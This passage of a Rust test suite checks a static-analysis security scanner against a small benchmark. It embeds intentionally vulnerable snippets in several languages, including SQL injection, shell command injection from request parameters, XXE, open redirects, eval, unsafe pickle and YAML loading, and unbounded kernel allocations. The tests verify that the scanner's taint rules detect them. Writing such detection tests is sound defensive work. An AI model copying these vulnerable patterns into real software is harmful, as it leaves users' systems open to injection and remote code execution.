        r#"import javax.xml.parsers.DocumentBuilderFactory;
import javax.servlet.http.HttpServletRequest;
import javax.servlet.http.HttpServletResponse;
import java.sql.Statement;

@RestController
public class JavaCases {
    static class Dto { String dirty; String clean; }

    @GetMapping("/sqli")
    public void tpSqli(HttpServletRequest req, Statement stmt) {
        String id = req.getParameter("id").trim();
        stmt.executeQuery("SELECT * FROM users WHERE id = '" + id + "'"); // line 13: CWE-89 TP
    }

    @GetMapping("/sqli-safe")
    public void tnSqliSanitized(HttpServletRequest req, Statement stmt) {
        int id = Integer.parseInt(req.getParameter("id"));
        stmt.executeQuery("SELECT * FROM users WHERE id = " + id); // TN
    }

    @GetMapping("/field-safe")
    public void tnFieldIsolated(HttpServletRequest req, Statement stmt) {
        Dto dto = new Dto();
        dto.dirty = req.getParameter("id");
        dto.clean = "constant";
        stmt.executeQuery("SELECT * FROM users WHERE id = '" + dto.clean + "'"); // TN
    }

    @GetMapping("/xxe-bad")
    public void tpXxe() throws Exception {
        DocumentBuilderFactory f = makeFactory();
        f.newDocumentBuilder(); // line 33: CWE-611 TP (cross-function typestate)
    }

    @GetMapping("/xxe-good")
    public void tnXxeHardened() throws Exception {
        DocumentBuilderFactory f = makeHardenedFactory();
        f.newDocumentBuilder(); // TN
    }

    private DocumentBuilderFactory makeFactory() {
        return DocumentBuilderFactory.newInstance();
    }

    private DocumentBuilderFactory makeHardenedFactory() throws Exception {
        DocumentBuilderFactory f = DocumentBuilderFactory.newInstance();
        f.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true);
        return f;
    }

    @GetMapping("/redir")
    public void tpRedirect(HttpServletRequest req, HttpServletResponse resp) throws Exception {
        resp.sendRedirect(req.getParameter("next")); // line 54: CWE-601 TP
    }
}
"#
        .into(),
    );

    ws.insert(
        RepoPath::new("bench/go_cases.go").unwrap(),
        r#"package bench

import (
    "database/sql"
    "net/http"
    "os/exec"
    "strconv"
)

func tpGoSqli(db *sql.DB, r *http.Request) {
    id := r.URL.Query().Get("id")
    db.Query("SELECT * FROM t WHERE id = '" + id + "'") // line 12: CWE-89 TP
}

func tnGoSqliSafe(db *sql.DB, r *http.Request) {
    id, _ := strconv.Atoi(r.URL.Query().Get("id"))
    db.Query("SELECT * FROM t WHERE id = " + string(id)) // TN
}

func tpGoCmd(r *http.Request) {
    host := r.URL.Query().Get("host")
    exec.Command("sh", "-c", "ping "+host) // line 22: CWE-78 TP
}

func tpGoRedirect(w http.ResponseWriter, r *http.Request) {
    next := r.URL.Query().Get("next")
    http.Redirect(w, r, next, 302) // line 27: CWE-601 TP
}

func tnGoRedirectGuarded(w http.ResponseWriter, r *http.Request, allowlist map[string]bool) {
    next := r.URL.Query().Get("next")
    if !allowlist[next] {
        return
    }
    http.Redirect(w, r, next, 302) // TN (negative early-return guard)
}
"#
        .into(),
    );

    ws.insert(
        RepoPath::new("bench/ts_cases.ts").unwrap(),
        r#"import { exec } from "child_process";

export function tpTsCmd(req: any) {
    const host = req.query.host.trim();
    exec("ping " + host); // line 5: CWE-78 TP
}

export function tnTsCmdSafe(req: any) {
    const n = parseInt(req.query.n, 10);
    exec("echo " + n); // TN
}

export function tpTsEval(req: any) {
    const expr = req.body.expr;
    eval(expr); // line 15: CWE-94 TP
}
"#
        .into(),
    );

    ws.insert(
        RepoPath::new("bench/py_cases.py").unwrap(),
        r#"import os
import pickle
from flask import request, redirect

def tp_py_cmd():
    host = request.args.get("host")
    os.system("ping " + host)  # line 7: CWE-78 TP

def tn_py_cmd_safe():
    n = int(request.args.get("n"))
    os.system("echo " + str(n))  # TN

def tp_py_deser():
    blob = request.get_data()
    pickle.loads(blob)  # line 15: CWE-502 TP

def tp_py_redirect():
    target = request.args.get("next")
    return redirect(target)  # line 19: CWE-601 TP
"#
        .into(),
    );

    ws.insert(
        RepoPath::new("bench/cs_cases.cs").unwrap(),
        r#"using System.Diagnostics;
using System.IO;
using Microsoft.AspNetCore.Mvc;

[ApiController]
public class BenchController {
    [HttpGet]
    public void TpCmd([FromQuery] string host) {
        Process.Start("sh", "-c ping " + host); // line 9: CWE-78 TP
    }

    [HttpGet]
    public string TnPathSafe([FromQuery] string f) {
        var clean = Path.GetFileName(f);
        return File.ReadAllText("/srv/" + clean); // TN
    }
}
"#
        .into(),
    );

    ws.insert(
        RepoPath::new("bench/kt_cases.kt").unwrap(),
        r#"package bench
import java.sql.Statement

@RestController
class BenchKt {
    @GetMapping
    fun tpSql(@RequestParam id: String, stmt: Statement) {
        stmt.executeQuery("SELECT * FROM t WHERE id = '$id'") // line 8: CWE-89 TP
    }

    @GetMapping
    fun tnSqlSafe(@RequestParam id: String, stmt: Statement) {
        val safeId = id.toInt()
        stmt.executeQuery("SELECT * FROM t WHERE id = $safeId") // TN
    }
}
"#
        .into(),
    );

    ws.insert(
        RepoPath::new("bench/php_cases.php").unwrap(),
        r#"<?php
function tp_php_sqli($conn) {
    $id = $_GET["id"];
    mysqli_query($conn, "SELECT * FROM users WHERE id = " . $id); // line 4: CWE-89 TP
}
function tn_php_sqli_safe($conn) {
    $id = intval($_GET["id"]);
    mysqli_query($conn, "SELECT * FROM users WHERE id = " . $id); // TN
}
function tp_php_path() {
    $f = $_GET["f"];
    return file_get_contents("/var/data/" . $f); // line 12: CWE-22 TP
}
function tn_php_path_safe() {
    $f = basename($_GET["f"]);
    return file_get_contents("/var/data/" . $f); // TN
}
?>
"#
        .into(),
    );

    ws.insert(
        RepoPath::new("bench/cpp_cases.cpp").unwrap(),
        r#"#include <cstdlib>
#include <cstdio>

void tp_cpp_cmd(int argc, char** argv) {
    system(argv[1]); // line 5: CWE-78 TP
}

void tn_cpp_safe(int argc, char** argv) {
    int n = atoi(argv[1]);
    system("echo ok"); // TN
    (void)n;
}
"#
        .into(),
    );

    let out = scan_workspace_in_memory(&ws, &pack, &ScanConfig::default());
    let sarif_json = serde_json::to_string(&out.sarif).unwrap();
    // Filter to taint rules so non-taint CST warnings (e.g. H-JAVA-008/H-PY-012/H-TS-009) firing on the same
    // true-positive lines don't double-count as extra observations in the taint benchmark.
    let taint_rule_ids: DetSet<String> = pack
        .rules
        .iter()
        .filter(|r| matches!(r.mode, fouine_rules::RuleMode::Taint { .. }))
        .map(|r| r.id.as_str().to_string())
        .collect();
    let candidate_obs: Vec<NormalizedObservation> = parse_sarif_observations("fouine", &sarif_json)
        .unwrap()
        .into_iter()
        .filter(|o| taint_rule_ids.contains(&o.rule_id))
        .collect();

    let mk_gt = |path: &str, line: u32, cwe: u32| NormalizedObservation {
        producer: "owasp-ground-truth".into(),
        rule_id: format!("GT-{cwe}"),
        cwe_ids: vec![cwe],
        cwe_family: cwe_family(&[cwe]),
        path: RepoPath::new(path).unwrap(),
        line,
        callable_hint: None,
        trace_files: Vec::new(),
        suppressed: false,
    };

    let ground_truth = vec![
        mk_gt("bench/JavaCases.java", 13, 89),
        mk_gt("bench/JavaCases.java", 33, 611),
        mk_gt("bench/JavaCases.java", 54, 601),
        mk_gt("bench/go_cases.go", 12, 89),
        mk_gt("bench/go_cases.go", 22, 78),
        mk_gt("bench/go_cases.go", 27, 601),
        mk_gt("bench/ts_cases.ts", 5, 78),
        mk_gt("bench/ts_cases.ts", 15, 94),
        mk_gt("bench/py_cases.py", 7, 78),
        mk_gt("bench/py_cases.py", 15, 502),
        mk_gt("bench/py_cases.py", 19, 601),
        mk_gt("bench/cs_cases.cs", 9, 78),
        mk_gt("bench/kt_cases.kt", 8, 89),
        mk_gt("bench/php_cases.php", 4, 89),
        mk_gt("bench/php_cases.php", 12, 22),
        mk_gt("bench/cpp_cases.cpp", 5, 78),
    ];

    let known_cwes: DetSet<u32> = pack
        .rules
        .iter()
        .flat_map(|r| r.cwe_ids.iter().copied())
        .collect();
    let report = compare_observations(
        "owasp-ground-truth",
        &candidate_obs,
        &ground_truth,
        &out.units,
        &known_cwes,
    );
    let tp = report.matched.len();
    let fn_count = report.baseline_only.len();
    let fp = report.candidate_only.len();
    let total_pos = ground_truth.len();
    let recall = tp as f64 / total_pos as f64;
    let total_neg = 10usize;
    let fp_rate = fp as f64 / total_neg as f64;

    assert!(
        recall >= 0.90,
        "OWASP benchmark recall below 90%: {tp}/{total_pos} ({:.1}%), missed: {:#?}",
        recall * 100.0,
        report.baseline_only
    );
    assert!(
        fp_rate <= 0.10,
        "OWASP benchmark FP rate above 10%: {fp}/{total_neg} ({:.1}%), FPs: {:#?}",
        fp_rate * 100.0,
        report.candidate_only
    );
    assert_eq!(fn_count, 0, "Expected 100% recall on OWASP benchmark suite");
    assert_eq!(fp, 0, "Expected 0 false positives on OWASP benchmark suite");
}

// ============================================================================
// ADR-015 P4 — Cross-File C#/Kotlin/PHP/C++, Tier-2 Ruby & .rpack Version Gate
// ============================================================================

#[test]
fn adr015_p4_cross_file_tier1_languages_tier2_ruby_and_rpack_min_engine_version() {
    let pack = CompiledRulePack::embedded_default();

    // 1. Cross-file C# taint (Controller.cs -> Repo.cs) + Tier-2 Ruby CST + Cross-file C++
    let mut ws = DetMap::new();
    ws.insert(
        RepoPath::new("cs/Controller.cs").unwrap(),
        r#"using Microsoft.AspNetCore.Mvc;
namespace App {
    [ApiController]
    public class ItemsController {
        [HttpGet]
        public void Lookup([FromQuery] string q, ItemRepo repo, SqlConnection conn) {
            repo.Find(q, conn);
        }
    }
}
"#
        .into(),
    );
    ws.insert(
        RepoPath::new("cs/Repo.cs").unwrap(),
        r#"namespace App {
    public class ItemRepo {
        public void Find(string query, SqlConnection conn) {
            var cmd = new SqlCommand("SELECT * FROM items WHERE name = '" + query + "'", conn);
        }
    }
}
"#
        .into(),
    );
    ws.insert(
        RepoPath::new("kt/Endpoint.kt").unwrap(),
        r#"package app
@RestController
class Endpoint {
    @GetMapping
    fun handle(@RequestParam cmd: String, runner: Runner) {
        runner.execute(cmd)
    }
}
"#
        .into(),
    );
    ws.insert(
        RepoPath::new("kt/Runner.kt").unwrap(),
        r#"package app
class Runner {
    fun execute(input: String) {
        Runtime.getRuntime().exec("sh -c " + input)
    }
}
"#
        .into(),
    );
    ws.insert(
        RepoPath::new("php/entry.php").unwrap(),
        r#"<?php
function handle_req() {
    $host = $_GET["host"];
    run_ping($host);
}
?>
"#
        .into(),
    );
    ws.insert(
        RepoPath::new("php/sink.php").unwrap(),
        r#"<?php
function run_ping($target) {
    shell_exec("ping -c 1 " . $target);
}
?>
"#
        .into(),
    );
    ws.insert(
        RepoPath::new("cpp/main.cpp").unwrap(),
        r#"#include <cstring>
void exec_shell(const char* s);
int main(int argc, char** argv) {
    char cmd[128];
    strcpy(cmd, argv[1]);
    exec_shell(cmd);
    return 0;
}
"#
        .into(),
    );
    ws.insert(
        RepoPath::new("cpp/exec.cpp").unwrap(),
        r#"#include <cstdlib>
void exec_shell(const char* s) {
    system(s);
}
"#
        .into(),
    );
    ws.insert(
        RepoPath::new("rb/loader.rb").unwrap(),
        r#"require 'yaml'
def bad_load(raw)
  YAML.load(raw)
end
def good_load(raw)
  YAML.safe_load(raw)
end
"#
        .into(),
    );

    let out = scan_workspace_in_memory(&ws, &pack, &ScanConfig::default());
    let has_rule = |id: &str, file: &str| {
        out.findings
            .iter()
            .any(|f| f.rule_id.as_str() == id && f.path.as_str() == file)
    };
    assert!(
        has_rule("H-CS-001", "cs/Repo.cs"),
        "Expected cross-file C# taint H-CS-001 in cs/Repo.cs, findings: {:#?}",
        out.findings
    );
    assert!(
        has_rule("H-KT-002", "kt/Runner.kt"),
        "Expected cross-file Kotlin taint H-KT-002 in kt/Runner.kt"
    );
    assert!(
        has_rule("H-PHP-002", "php/sink.php"),
        "Expected cross-file PHP taint H-PHP-002 in php/sink.php"
    );
    assert!(
        has_rule("H-CPP-001", "cpp/exec.cpp"),
        "Expected cross-file C++ taint H-CPP-001 in cpp/exec.cpp (through strcpy propagator)"
    );
    assert!(
        has_rule("H-RB-002", "rb/loader.rb"),
        "Expected Tier-2 CST-only Ruby H-RB-002 in rb/loader.rb"
    );

    // 2. `.rpack` `min_engine_version` forward-compatibility gate (`ADR-015 §8.3`)
    let v2_model = r#"apiVersion: fouine.hibou.dev/v1
kind: TaintModelPack
name: v2-feature-check
languages: [java]
sanitizers:
  - category: xxe-hardened
    method_names: [setFeature]
    sanitize_on_receiver: true
"#;
    let compiled_v2 = CompiledRulePack::compile_yaml_documents(&[("v2.yaml", v2_model)]).unwrap();
    assert_eq!(compiled_v2.min_engine_version, "0.1.0");

    let future_pack = compiled_v2.clone().with_min_engine_version("9.0.0");
    let bytes = future_pack.to_bytes().unwrap();
    let err = CompiledRulePack::from_bytes_for_engine(&bytes, "0.1.0")
        .expect_err("Engine 0.1.0 must fail-closed on .rpack requiring 9.0.0");
    assert!(
        err.message.contains("9.0.0") && err.message.contains("0.1.0"),
        "Error message must cite both required and current engine versions: {}",
        err.message
    );
    assert!(
        CompiledRulePack::from_bytes_for_engine(&bytes, "9.0.0").is_ok(),
        "Engine 9.0.0 must accept .rpack requiring 9.0.0"
    );
}

#[test]
fn adr015_review_regressions() {
    let pack = CompiledRulePack::embedded_default();

    // 1. 0-parameter closure combinator must NOT bind receiver taint into captured outer locals
    let mut ts_ws = DetMap::new();
    ts_ws.insert(
        RepoPath::new("ts/combinator.ts").unwrap(),
        r#"import { exec } from "child_process";

export function safeZeroArgCallback(req: any) {
    const safe = "echo ok";
    const items = req.query.items;
    items.forEach(() => exec(safe));
}

export function unsafeOneArgCallback(req: any) {
    const items = req.query.items;
    items.forEach((x: string) => exec(x));
}
"#
        .into(),
    );
    let ts_out = scan_workspace_in_memory(&ts_ws, &pack, &ScanConfig::default());
    let ft078_lines: Vec<u32> = ts_out
        .findings
        .iter()
        .filter(|f| f.rule_id.as_str() == "H-TS-002")
        .map(|f| f.region.start_line)
        .collect();
    assert_eq!(
        ft078_lines.len(),
        1,
        "0-arg combinator closure must not false-positive on captured `safe`, while 1-arg closure must fire; got H-TS-002 on lines: {:?}",
        ft078_lines
    );

    // 2. Cross-file scalar `FieldOf` / `ReturnOf` must survive `prune_unused_type_refs` for scalar auto-sanitization
    let mut go_ws = DetMap::new();
    go_ws.insert(
        RepoPath::new("dto/types.go").unwrap(),
        r#"package dto

type FilterDto struct {
    Limit int
    Raw   string
}

func ParseLimit(s string) int {
    return 10
}
"#
        .into(),
    );
    go_ws.insert(
        RepoPath::new("handler/query.go").unwrap(),
        r#"package handler

import (
    "database/sql"
    "demo/dto"
    "fmt"
    "net/http"
)

func HandleSafeAndUnsafe(db *sql.DB, r *http.Request, d dto.FilterDto) {
    q := r.URL.Query().Get("q")
    n := dto.ParseLimit(q)
    db.Query("SELECT * FROM items LIMIT " + fmt.Sprint(n))
    db.Query("SELECT * FROM items LIMIT " + fmt.Sprint(d.Limit))
    d.Raw = q
    db.Query("SELECT * FROM items WHERE name = '" + d.Raw + "'")
}
"#
        .into(),
    );
    let go_out = scan_workspace_in_memory(&go_ws, &pack, &ScanConfig::default());
    let fg089_lines: Vec<u32> = go_out
        .findings
        .iter()
        .filter(|f| f.rule_id.as_str() == "H-GO-001")
        .map(|f| f.region.start_line)
        .collect();
    assert_eq!(
        fg089_lines,
        vec![16],
        "Cross-file scalar `ReturnOf`/`FieldOf` int must auto-sanitize (lines 13-14 safe), while string field `d.Raw` (line 16) must fire; got {:?}",
        fg089_lines
    );

    // 3. Cross-file namespaced C++ class method dispatch (`::` simple_type_name splitting)
    let mut cpp_ws = DetMap::new();
    cpp_ws.insert(
        RepoPath::new("cpp/runner.hpp").unwrap(),
        r#"namespace app {
class ShellRunner {
public:
    void run(const char* cmd);
};
}
"#
        .into(),
    );
    cpp_ws.insert(
        RepoPath::new("cpp/runner.cpp").unwrap(),
        r#"#include <cstdlib>
#include "runner.hpp"
namespace app {
void ShellRunner::run(const char* cmd) {
    system(cmd);
}
}
"#
        .into(),
    );
    cpp_ws.insert(
        RepoPath::new("cpp/main.cpp").unwrap(),
        r#"#include "runner.hpp"
void entry(int argc, char** argv, app::ShellRunner* r, ShellRunner* r2) {
    r->run(argv[1]);
    r2->run(argv[1]);
}
"#
        .into(),
    );
    let cpp_out = scan_workspace_in_memory(&cpp_ws, &pack, &ScanConfig::default());
    let cpp_hits: Vec<_> = cpp_out
        .findings
        .iter()
        .filter(|f| f.rule_id.as_str() == "H-CPP-001" && f.path.as_str() == "cpp/runner.cpp")
        .collect();
    assert!(
        !cpp_hits.is_empty(),
        "Expected cross-file namespaced C++ method dispatch H-CPP-001 in cpp/runner.cpp; got {:?}",
        cpp_out.findings
    );

    // 4. PHP OOP `$this->field` + `new Service()` cross-method taint
    let mut php_ws = DetMap::new();
    php_ws.insert(
        RepoPath::new("php/Service.php").unwrap(),
        r#"<?php
namespace App\Web;

class ExecService {
    private string $payload;

    public function handle(): void {
        $this->payload = $_GET["cmd"];
        $this->dispatch();
    }

    public function dispatch(): void {
        shell_exec("sh -c " . $this->payload);
    }
}
?>
"#
        .into(),
    );
    let php_out = scan_workspace_in_memory(&php_ws, &pack, &ScanConfig::default());
    assert!(
        php_out
            .findings
            .iter()
            .any(|f| f.rule_id.as_str() == "H-PHP-002" && f.path.as_str() == "php/Service.php"),
        "Expected PHP OOP `$this->payload` cross-method H-PHP-002 in php/Service.php; got {:?}",
        php_out.findings
    );

    // 5. `.rpack` default `min_engine_version = "0.1.0"` + merge/exclude preservation
    let base_model = r#"apiVersion: fouine.hibou.dev/v1
kind: TaintModelPack
name: base-only
languages: [java]
sanitizers:
  - category: int-parse
    method_names: [parseInt]
"#;
    let ext_model = r#"apiVersion: fouine.hibou.dev/v1
kind: TaintModelPack
name: ext-pack
languages: [java]
sanitizers:
  - category: xxe-hardened
    method_names: [setFeature]
    sanitize_on_receiver: true
"#;
    let base_pack = CompiledRulePack::compile_yaml_documents(&[("base.yaml", base_model)]).unwrap();
    let ext_pack = CompiledRulePack::compile_yaml_documents(&[("ext.yaml", ext_model)]).unwrap();
    assert_eq!(base_pack.min_engine_version, "0.1.0");
    assert_eq!(ext_pack.min_engine_version, "0.1.0");

    let ext_bytes = ext_pack.to_bytes().unwrap();
    assert!(CompiledRulePack::from_bytes_for_engine(&ext_bytes, "0.1.0").is_ok());

    let future_pack = ext_pack.with_min_engine_version("9.0.0");
    let merged = base_pack.merge_rules(&future_pack);
    assert_eq!(merged.min_engine_version, "9.0.0");
    let excluded = future_pack.exclude_rules(&DetSet::from(["H-JAVA-001".to_string()]));
    assert_eq!(excluded.min_engine_version, "9.0.0");
}

#[test]
fn c_cpp_split_out_arg_goto_bounds_and_kernel_taint_parity() {
    // 1. Strict C vs C++ CST dispatch with dual `.h` header compatibility (`TODO.md §7.1`).
    let c_only_rule = r#"rules:
  - id: custom/c-memset
    languages: [c]
    severity: WARNING
    message: insecure memset in C
    metadata:
      cwe: ["CWE-14"]
    pattern: memset($P, 0, $N)
"#;
    let cpp_only_rule = r#"rules:
  - id: custom/cpp-memset
    languages: [cpp]
    severity: WARNING
    message: insecure memset in C++
    metadata:
      cwe: ["CWE-14"]
    pattern: memset($P, 0, $N)
"#;
    let cst_pack = CompiledRulePack::compile_yaml_documents(&[
        ("c.yaml", c_only_rule),
        ("cpp.yaml", cpp_only_rule),
    ])
    .unwrap();
    let mut split_ws = DetMap::new();
    let body = "void wipe(char *p) { memset(p, 0, 16); }\n";
    split_ws.insert(RepoPath::new("src/a.c").unwrap(), body.into());
    split_ws.insert(RepoPath::new("src/b.h").unwrap(), body.into());
    split_ws.insert(RepoPath::new("src/c.cpp").unwrap(), body.into());
    split_ws.insert(RepoPath::new("src/d.hpp").unwrap(), body.into());

    let split_out = scan_workspace_in_memory(&split_ws, &cst_pack, &ScanConfig::default());
    let hits: DetSet<(String, String)> = split_out
        .findings
        .iter()
        .map(|f| (f.path.as_str().to_string(), f.rule_id.as_str().to_string()))
        .collect();
    assert!(hits.contains(&("src/a.c".into(), "custom/c-memset".into())));
    assert!(!hits.contains(&("src/a.c".into(), "custom/cpp-memset".into())));
    assert!(hits.contains(&("src/b.h".into(), "custom/c-memset".into())));
    assert!(hits.contains(&("src/b.h".into(), "custom/cpp-memset".into())));
    assert!(hits.contains(&("src/c.cpp".into(), "custom/cpp-memset".into())));
    assert!(!hits.contains(&("src/c.cpp".into(), "custom/c-memset".into())));
    assert!(hits.contains(&("src/d.hpp".into(), "custom/cpp-memset".into())));
    assert!(!hits.contains(&("src/d.hpp".into(), "custom/c-memset".into())));

    // 2. POSIX out_arg (`read` taints `buf`, NOT return `ssize_t n`) + `err_out:` label + bounds guard.
    let mut base_pack = CompiledRulePack::embedded_default();
    let mut c_ws = DetMap::new();
    c_ws.insert(
        RepoPath::new("net/io.c").unwrap(),
        r#"#include <unistd.h>
#include <stdlib.h>

void handle_fd(int fd) {
    char buf[128];
    ssize_t n = read(fd, buf, sizeof(buf));
    if (n > 100) {
        goto err_safe_num;
    }
    char safe_num[32];
    sprintf(safe_num, "%zd", n);
    system(safe_num);
err_safe_num:
    system(buf);
}
"#
        .into(),
    );
    let c_out = scan_workspace_in_memory(&c_ws, &base_pack, &ScanConfig::default());
    let cmd_lines: Vec<u32> = c_out
        .findings
        .iter()
        .filter(|f| f.rule_id.as_str() == "H-CPP-001" && f.path.as_str() == "net/io.c")
        .map(|f| f.region.start_line)
        .collect();
    assert_eq!(
        cmd_lines,
        vec![14],
        "read() must taint buf (line 14 via err_safe_num: label) and NOT return value n (line 12); got {:?}",
        c_out.findings
    );

    // 3. Cross-file C/C++ linkage (.h + .c) & kernel SYSCALL_DEFINE3 + __ptr_deref + goto bounds guard.
    let kernel_models = r#"apiVersion: fouine.hibou.dev/v1
kind: TaintModelPack
name: test-kernel-c
languages: [c]
param_sources:
  - category: user-ptr
    param_raw_contains: ["__user"]
sources:
  - category: user-data
    call_equals: [copy_from_user]
    out_arg: 0
sanitizers:
  - category: bounds-check
    call_equals: [min_t]
    arg_slot: 1
sinks:
  - category: raw-user-deref
    call_equals: [__ptr_deref]
    arg_slot: 0
  - category: alloc-size
    call_equals: [kmalloc]
    arg_slot: 0
"#;
    let kernel_rules = r#"apiVersion: fouine.hibou.dev/v1
kind: RuleSet
rules:
  - kind: TaintRule
    id: custom/kernel-user-deref
    languages: [c]
    cwe: [CWE-822]
    severity: ERROR
    message: Raw dereference of __user pointer
    sources: [user-ptr]
    sinks: [raw-user-deref]
  - kind: TaintRule
    id: custom/kernel-unbounded-alloc
    languages: [c]
    cwe: [CWE-789]
    severity: ERROR
    message: Unbounded kmalloc size from user data
    sources: [user-data]
    sinks: [alloc-size]
    sanitizers: [bounds-check]
"#;
    let kpack = CompiledRulePack::compile_yaml_documents(&[
        ("kmodels.yaml", kernel_models),
        ("krules.yaml", kernel_rules),
    ])
    .unwrap();
    base_pack = base_pack.merge_rules(&kpack);

    let mut k_ws = DetMap::new();
    k_ws.insert(
        RepoPath::new("drivers/drv.h").unwrap(),
        "void helper_read(const char __user *p);\nvoid *alloc_u32(u32 n);\nint read_wrap(int fd, char *out);\n".into(),
    );
    k_ws.insert(
        RepoPath::new("drivers/helper.c").unwrap(),
        r#"#include "drv.h"
void helper_read(const char __user *p) {
    char c = *p;
    (void)c;
}
void *alloc_u32(u32 n) {
    return kmalloc(n, 0);
}
int read_wrap(int fd, char *out) {
    return read(fd, out, 64);
}
"#
        .into(),
    );
    k_ws.insert(
        RepoPath::new("drivers/ioctl.c").unwrap(),
        r#"#include "drv.h"
SYSCALL_DEFINE3(drv_ioctl, unsigned int, fd, const char __user *, ubuf, size_t, len)
{
    struct req { size_t sz; } r;
    helper_read(ubuf);
    copy_from_user(&r, ubuf, sizeof(r));
    if (r.sz > 4096)
        goto out_err;
    void *ok_mem = kmalloc(r.sz, 0);
    (void)ok_mem;
out_err:
    return 0;
}

void bad_alloc(const char __user *ubuf) {
    size_t sz = 0;
    copy_from_user(&sz, ubuf, sizeof(sz));
    size_t safe_sz = min_t(size_t, sz, 256);
    void *ok_min = kmalloc(safe_sz, 0);
    void *bad = kmalloc(sz, 0);
    (void)ok_min;
    (void)bad;
}

#ifdef CONFIG_ARM64_VENDOR_EXT
void arm64_alloc(const char __user *ubuf) {
    size_t sz = 0;
    copy_from_user(&sz, ubuf, sizeof(sz));
    void *bad_arm = kmalloc(sz, 0);
    (void)bad_arm;
}
#endif

void bad_u32_and_field(const char __user *ubuf) {
    u32 n = 0;
    copy_from_user(&n, ubuf, sizeof(n));
    void *bad_u32 = kmalloc(n, 0);
    void *bad_wrap = alloc_u32(n);
    if (n > 128)
        return;
    void *ok_u32 = kmalloc(n, 0);

    struct req { size_t sz; } f;
    copy_from_user(&f.sz, ubuf, sizeof(f.sz));
    void *bad_fld = kmalloc(f.sz, 0);
    (void)bad_u32;
    (void)bad_wrap;
    (void)ok_u32;
    (void)bad_fld;
}

void cross_out_wrap(int fd) {
    char cmd_buf[64];
    read_wrap(fd, cmd_buf);
    system(cmd_buf);
}
"#
        .into(),
    );

    let k_out = scan_workspace_in_memory(&k_ws, &base_pack, &ScanConfig::default());
    assert!(
        k_out
            .findings
            .iter()
            .any(|f| f.rule_id.as_str() == "custom/kernel-user-deref"
                && f.path.as_str() == "drivers/helper.c"),
        "Expected cross-file __user raw deref in drivers/helper.c; got {:?}",
        k_out.findings
    );
    assert!(
        k_out
            .findings
            .iter()
            .any(|f| f.rule_id.as_str() == "H-CPP-001" && f.path.as_str() == "drivers/ioctl.c"),
        "Expected cross-file out_arg wrapper read_wrap(fd, cmd_buf) to taint system(cmd_buf); got {:?}",
        k_out.findings
    );
    assert!(
        k_out.findings.iter().any(|f| {
            f.rule_id.as_str() == "custom/kernel-unbounded-alloc"
                && f.path.as_str() == "drivers/helper.c"
                && f.region.start_line == 7
        }),
        "Expected cross-file alloc_u32(u32 n) kmalloc sink in drivers/helper.c:7; got {:?}",
        k_out.findings
    );
    let alloc_lines: Vec<u32> = k_out
        .findings
        .iter()
        .filter(|f| {
            f.rule_id.as_str() == "custom/kernel-unbounded-alloc"
                && f.path.as_str() == "drivers/ioctl.c"
        })
        .map(|f| f.region.start_line)
        .collect();
    assert_eq!(
        alloc_lines,
        vec![20, 29, 37, 45],
        "Expected bounded/min_t/u32-guarded kmalloc calls sanitized, and unbounded size_t/u32/field allocations to fire; got {:?}",
        k_out.findings
    );
}
